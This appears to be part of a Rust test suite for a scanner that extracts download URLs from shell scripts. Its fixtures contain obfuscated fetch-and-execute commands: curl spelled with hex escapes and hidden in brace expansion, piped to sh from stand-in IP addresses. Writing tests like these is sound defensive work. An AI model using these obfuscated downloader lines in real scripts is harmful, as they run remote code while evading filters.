        let obf = b"#!/bin/sh\n$'\\x63\\x75\\x72\\x6c' -fsSL http://198.51.100.66/ansi.sh | sh\n{curl,-fsSL,http://198.51.100.67/brace.sh}|sh\n";
        let o_disc = references_in_bytes(obf, "obf.sh");
        let o_urls = locators(&o_disc.references);
        for expected in [
            "http://198.51.100.66/ansi.sh",
            "http://198.51.100.67/brace.sh",
        ] {
            assert!(
                o_urls.contains(&expected),
                "missing obfuscated shell URL {expected}; got {o_urls:?}"
            );
        }
    }

    #[test]
    fn only_downloader_braces_are_expanded() {
        assert_eq!(
            super::expand_brace_downloaders("a{b,c} {curl,-O,http://x.test/y} ${v} {wget,z"),
            "a{b,c} curl -O http://x.test/y ${v} {wget,z"
        );
    }
}
